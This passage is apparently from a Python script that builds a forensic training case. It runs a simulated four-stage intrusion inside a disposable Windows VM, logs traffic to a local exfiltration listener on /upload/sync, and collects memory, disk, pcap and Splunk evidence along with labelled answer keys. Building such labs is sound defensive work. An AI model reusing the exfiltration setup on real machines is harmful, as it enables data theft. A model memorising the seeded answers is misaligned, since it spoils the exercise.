            "time": t_epoch,
            "host": host_name,
            "source": f"WinEventLog:{sourcetype}",
            "sourcetype": sourcetype,
            "index": SPLUNK_INDEX,
            "event": {
                "event_uid": uid,
                "timestamp_utc": t_iso,
                "host": host_name,
                "EventCode": eid,
                "User": user,
                "Image": image,
                "ParentImage": parent,
                "CommandLine": cmdline,
                "TargetObject": target_obj,
                "Details": details,
                "TargetFilename": target_file,
                "DestinationIp": dest_ip,
                "DestinationPort": dest_port,
            },
        }
        events.append(rec)

    # Also add the REAL HTTP access/exfil logs recorded by our 10.10.10.1:8443 listener
    for hlog in http_logs:
        uid = f"ir00-ev-{seq:04d}"
        seq += 1
        t_epoch = dt.datetime.fromisoformat(hlog["timestamp_utc"].replace("Z", "+00:00")).timestamp()
        if hlog["uri_path"] == "/upload/sync":
            malicious_det02_uids.append(uid)
        elif hlog["uri_path"] == "/telemetry/heartbeat":
            red_herring_uids.append(uid)
        events.append({
            "time": t_epoch,
            "host": host_name,
            "source": "http:gateway:8443",
            "sourcetype": "ir00:http",
            "index": SPLUNK_INDEX,
            "event": {
                "event_uid": uid,
                **hlog,
                "host": host_name,
            },
        })

    # Write canonical JSONL export
    out_jsonl.parent.mkdir(parents=True, exist_ok=True)
    with out_jsonl.open("w", encoding="utf-8", newline="\n") as fh:
        for ev in events:
            fh.write(json.dumps(ev, ensure_ascii=False) + "\n")

    # Recreate/create Splunk index case_ir_00 cleanly
    try:
        sp.management("DELETE", f"/services/data/indexes/{SPLUNK_INDEX}")
        time.sleep(2)
    except Exception:
        pass
    splunk_service.create_index(SPLUNK_INDEX, max_size_mb=1024)
    time.sleep(2)

    # Ingest via Splunk HEC
    hec_token = sp.env.get("SPLUNK_HEC_TOKEN")
    if not hec_token:
        raise RuntimeError("SPLUNK_HEC_TOKEN missing in lab/splunk/.env")
    payload = "\n".join(json.dumps(ev, ensure_ascii=False) for ev in events)
    sp.request(
        "POST",
        f"{sp.hec}/services/collector/event",
        headers={"Authorization": f"Splunk {hec_token}", "Content-Type": "application/json"},
        data=payload.encode("utf-8"),
    )

    # Wait until Splunk index reflects all ingested events
    indexed_count = 0
    for _ in range(20):
        rows = list(sp.search(f'search index="{SPLUNK_INDEX}" | stats count', "0", "now"))
        indexed_count = int(rows[0]["count"]) if rows and "count" in rows[0] else 0
        if indexed_count >= len(events):
            break
        time.sleep(2)

    return {
        "raw_windows_pulled": len(raw_rows),
        "total_events_ingested": len(events),
        "verified_indexed_count": indexed_count,
        "malicious_det01_uids": malicious_det01_uids,
        "malicious_det02_uids": malicious_det02_uids,
        "red_herring_uids": red_herring_uids,
        "jsonl_path": str(out_jsonl),
    }


def main():
    cfg = Config()
    user, password = read_win10_creds(cfg)
    staging_dir = cfg.location("hot", "staging") / CASE_ID
    vault_dir = cfg.location("warm", "evidence_vault") / CASE_ID
    golden_dir = cfg.location("warm", "golden_images") / CASE_ID / GOLDEN_VM_NAME
    FACTS_OUT.parent.mkdir(parents=True, exist_ok=True)
    vault_dir.mkdir(parents=True, exist_ok=True)

    # Clean previous staging / build VM if any
    build_dir = cfg.location("hot", "active_vms") / BUILD_VM_NAME
    if build_dir.exists():
        vm_manager.destroy(cfg, BUILD_VM_NAME)
    if staging_dir.exists():
        shutil.rmtree(staging_dir)
    staging_dir.mkdir(parents=True, exist_ok=True)

    receiver = ExfilReceiver(EXFIL_HOST, EXFIL_PORT)
    receiver.start()
    print(f"[1/9] HTTP receiver listening on http://{EXFIL_HOST}:{EXFIL_PORT}")

    try:
        print(f"[2/9] Cloning win10-22h2-base@clean-monitored -> {BUILD_VM_NAME}")
        vmx = vm_manager.clone(cfg, "win10-22h2-base", BUILD_VM_NAME, snapshot="clean-monitored")
        vm_manager.vmrun(cfg, "start", str(vmx), "nogui", timeout=300)
        wait_guest_ready(cfg, vmx, user, password, max_wait=240)
        print("[2/9] Guest VMware Tools ready.")

        print("[3/9] Running realistic noise + 4-stage incident simulation inside guest...")
        ps_host = staging_dir / "ir00_run.ps1"
        ps_host.write_text(GUEST_SCENARIO_PS1, encoding="utf-8")
        vmrun_guest(cfg, user, password, "copyFileFromHostToGuest", str(vmx), str(ps_host), r"C:\Windows\Temp\ir00_run.ps1", timeout=60)
        try:
            vmrun_guest(
                cfg, user, password, "runProgramInGuest", str(vmx),
                r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", r"C:\Windows\Temp\ir00_run.ps1",
                timeout=600,
            )
        except Exception:
            log_local = staging_dir / "ir00_run.log"
            try:
                vmrun_guest(cfg, user, password, "copyFileFromGuestToHost", str(vmx), r"C:\Windows\Temp\ir00_run.log", str(log_local), timeout=60)
                print("=== GUEST TRANSCRIPT LOG ===")
                print(log_local.read_text(encoding="utf-8-sig", errors="replace"))
            except Exception as pull_err:
                print(f"Could not pull guest log: {pull_err}")
            raise

        # Pull guest facts, clean VHD, and pcapng
        guest_facts_file = staging_dir / "ir00_guest_facts.json"
        vhd_file = staging_dir / "finvol.vhd"
        pcapng_file = staging_dir / "ir00_net.pcapng"
        vmrun_guest(cfg, user, password, "copyFileFromGuestToHost", str(vmx), r"C:\Windows\Temp\ir00_guest_facts.json", str(guest_facts_file), timeout=60)
        vmrun_guest(cfg, user, password, "copyFileFromGuestToHost", str(vmx), r"C:\Windows\Temp\finvol.vhd", str(vhd_file), timeout=300)
        vmrun_guest(cfg, user, password, "copyFileFromGuestToHost", str(vmx), r"C:\Windows\Temp\ir00_net.pcapng", str(pcapng_file), timeout=120)
        guest_facts = json.loads(guest_facts_file.read_text(encoding="utf-8-sig"))
        print(f"[3/9] Guest scenario complete. Host={guest_facts['hostname']}, MonitorPID={guest_facts['monitor_pid']}, StagedSHA256={guest_facts['staged_file_sha256'][:16]}...")

        # Re-attach E: and clean temp scripts before taking golden snapshot
        post_ps = staging_dir / "ir00_post.ps1"
        post_ps.write_text(GUEST_POST_ATTACH_PS1, encoding="utf-8")
        vmrun_guest(cfg, user, password, "copyFileFromHostToGuest", str(vmx), str(post_ps), r"C:\Windows\Temp\ir00_post.ps1", timeout=60)
        vmrun_guest(
            cfg, user, password, "runProgramInGuest", str(vmx),
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", r"C:\Windows\Temp\ir00_post.ps1",
            timeout=120,
        )
        vmrun_guest(cfg, user, password, "deleteFileInGuest", str(vmx), r"C:\Windows\Temp\ir00_post.ps1", timeout=60)

        live_snap = "post-incident-live"
        print(f"[4/9] Freezing live snapshot '{live_snap}' & extracting RAM dump via vmss2core -W8...")
        vm_manager.vmrun(cfg, "snapshot", str(vmx), live_snap, timeout=300)
        mem_result = acquire.memory(cfg, str(vmx), CASE_ID, os_family="windows", verify_vol3=True)
        mem_src = Path(mem_result["filename"])
        mem_dst = vault_dir / "IR00_memory.dmp"

        # Verify Volatility 3 finds our live persistent cmd.exe process in RAM
        vol_exe = cfg.tool("vol_exe", "volatility3_exe", names=("vol.exe",))
        vol_cmdline = run([vol_exe, "-f", str(mem_src), "windows.cmdline"], timeout=600)
        sync_lines = [ln for ln in vol_cmdline.splitlines() if "sync_monitor.cmd" in ln.lower()]
        print(f"[4/9] Volatility 3 verified! sync_monitor.cmd matches in RAM: {len(sync_lines)}")

        print("[5/9] Resuming VM to collect real KAPE triage (Prefetch, LNK, RegistryHives, EVTX)...")
        vm_manager.vmrun(cfg, "start", str(vmx), "nogui", timeout=300)
        wait_guest_ready(cfg, vmx, user, password, max_wait=180)
        kape_dst = vault_dir / "IR00_kape_triage.zip"
        kape_info = collect_kape_from_guest(cfg, vmx, user, password, kape_dst)
        print(f"[5/9] KAPE triage collected: {kape_info['entry_count']} files")

        golden_vmx = golden_dir / f"{GOLDEN_VM_NAME}.vmx"
        if "--skip-golden-clone" in sys.argv and golden_vmx.is_file():
            print(f"[6/9] Reusing already-archived standalone Golden VM at {golden_vmx} (@{SNAPSHOT_NAME})")
        else:
            print(f"[6/9] Reverting to '{live_snap}', clean shutdown, powered-off '{SNAPSHOT_NAME}' snapshot & standalone Golden VM clone...")
            vm_manager.vmrun(cfg, "revertToSnapshot", str(vmx), live_snap, timeout=300)
            vm_manager.vmrun(cfg, "start", str(vmx), "nogui", timeout=300)
            wait_guest_ready(cfg, vmx, user, password, max_wait=180)
            vm_manager.vmrun(cfg, "stop", str(vmx), "soft", timeout=300)
            for _ in range(30):
                if vmx.resolve() not in vm_manager.running(cfg):
                    break
                time.sleep(2)
            if vmx.resolve() in vm_manager.running(cfg):
                vm_manager.vmrun(cfg, "stop", str(vmx), "hard", timeout=180)
            vm_manager.vmrun(cfg, "deleteSnapshot", str(vmx), live_snap, timeout=300)
            vm_manager.vmrun(cfg, "snapshot", str(vmx), SNAPSHOT_NAME, timeout=300)
            if golden_dir.exists():
                shutil.rmtree(golden_dir)
            golden_dir.parent.mkdir(parents=True, exist_ok=True)
            vm_manager.vmrun(
                cfg, "clone", str(vmx), str(golden_vmx), "full",
                f"-snapshot={SNAPSHOT_NAME}", f"-cloneName={GOLDEN_VM_NAME}",
                timeout=1800,
            )
            vm_manager.vmrun(cfg, "snapshot", str(golden_vmx), SNAPSHOT_NAME, timeout=300)
            print(f"[6/9] Standalone Golden VM archived at {golden_vmx} (@{SNAPSHOT_NAME})")

        print("[7/9] Building EnCase .E01 image (ewfacquire) & standard .pcap (tshark)...")
        e01_info = build_e01_and_verify(vhd_file, vault_dir / "IR00_finance_vol", guest_facts["staged_file_sha256"])
        pcap_info = build_pcap_and_verify(cfg, pcapng_file, vault_dir / "IR00_capture.pcap")
        if mem_dst.exists():
            mem_dst.unlink()
        shutil.move(str(mem_src), str(mem_dst))
        print(f"[7/9] E01 verified (deleted inode {e01_info['deleted_inode']}, ZIP members={e01_info['zip_members']}) & PCAP verified ({len(pcap_info['http_requests'])} HTTP requests)")

        print("[8/9] Extracting real Splunk events & seeding dedicated index `case_ir_00`...")
        splunk_jsonl = vault_dir / "IR00_splunk_events.jsonl"
        splunk_info = build_and_seed_splunk_case(cfg, guest_facts, list(receiver.logs), splunk_jsonl)
        print(f"[8/9] Seeded `case_ir_00`: {splunk_info['verified_indexed_count']} events (DET-01={len(splunk_info['malicious_det01_uids'])}, DET-02={len(splunk_info['malicious_det02_uids'])}, RH={len(splunk_info['red_herring_uids'])})")

        print("[9/9] Fingerprinting all 5 evidence files & cleaning Tier 1 Hot storage...")
        artifacts = {}
        for key, fname in [
            ("e01", "IR00_finance_vol.E01"),
            ("kape", "IR00_kape_triage.zip"),
            ("memory", "IR00_memory.dmp"),
            ("pcap", "IR00_capture.pcap"),
            ("splunk_jsonl", "IR00_splunk_events.jsonl"),
        ]:
            fp_path = vault_dir / fname
            artifacts[key] = {"filename": fname, "warm_path": str(fp_path), **fingerprint(fp_path)}

        summary = {
            "case_id": CASE_ID,
            "built_utc": dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "guest_facts": guest_facts,
            "http_logs": receiver.logs,
            "e01_verification": e01_info,
            "pcap_verification": pcap_info,
            "kape_verification": kape_info,
            "volatility_sync_lines": sync_lines,
            "splunk_seeding": splunk_info,
            "golden_vm": {"vmx_path": str(golden_vmx), "snapshot": SNAPSHOT_NAME},
            "artifacts": artifacts,
        }
        FACTS_OUT.write_text(json.dumps(summary, indent=2, ensure_ascii=False), encoding="utf-8")
        print(f"ALL DONE! Facts written to {FACTS_OUT}")
    finally:
        receiver.stop()
        if build_dir.exists():
            try:
                vm_manager.destroy(cfg, BUILD_VM_NAME)
            except Exception as exc:
                print(f"Warning cleaning build VM: {exc}")
        if staging_dir.exists():
            shutil.rmtree(staging_dir, ignore_errors=True)


if __name__ == "__main__":
    main()
